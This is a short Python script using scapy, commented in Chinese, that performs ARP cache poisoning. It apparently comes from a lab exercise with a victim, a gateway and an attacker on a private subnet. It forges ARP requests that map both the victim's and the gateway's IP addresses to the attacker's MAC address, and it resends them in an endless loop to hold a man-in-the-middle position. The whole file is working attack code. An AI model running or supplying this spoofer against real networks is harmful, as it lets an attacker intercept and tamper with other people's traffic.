from time import sleep

from scapy.arch import get_if_hwaddr
from scapy.layers.l2 import Ether, ARP, getmacbyip
from scapy.sendrecv import sendp

IP_A = "192.168.60.2"  # 受害者A的IP地址
IP_B = "192.168.60.1"  # 网关B的IP地址
IP_M = "192.168.60.3"  # 攻击者M的IP地址

iface = "eth0"

MAC_M = get_if_hwaddr(iface)  # 攻击者M的MAC地址
MAC_A = getmacbyip(IP_A)  # 受害者A的MAC地址
MAC_B = getmacbyip(IP_B)  # 网关B的MAC地址

print(f"MAC_A: {MAC_A}")
print(f"MAC_B: {MAC_B}")
print(f"MAC_M: {MAC_M}")

etherA = Ether(src=MAC_M, dst=MAC_A)  # 构造发送给A的ARP欺骗报文

etherB = Ether(src=MAC_M, dst=MAC_B)  # 构造发送给B的ARP欺骗报文


def make_spoofed_arp(src, dst, mac):
    arp = ARP()
    arp.op = 1  # ARP Request
    arp.hwsrc = MAC_M  # 伪造发送方MAC是攻击者M
    arp.psrc = src
    arp.hwdst = mac
    arp.pdst = dst
    return arp


arpA = make_spoofed_arp(IP_B, IP_A, MAC_A)  # 伪造发送给A的ARP请求，声称B的IP地址对应M的MAC地址
arpB = make_spoofed_arp(IP_A, IP_B, MAC_B)  # 伪造发送给B的ARP请求，声称A的IP地址对应M的MAC地址

pktA = etherA / arpA
pktB = etherB / arpB

while 1:
    print("[*] Sending spoofed ARP request...")
    sendp(pktA, iface=iface, verbose=False)
    sendp(pktB, iface=iface, verbose=False)
    sleep(5)
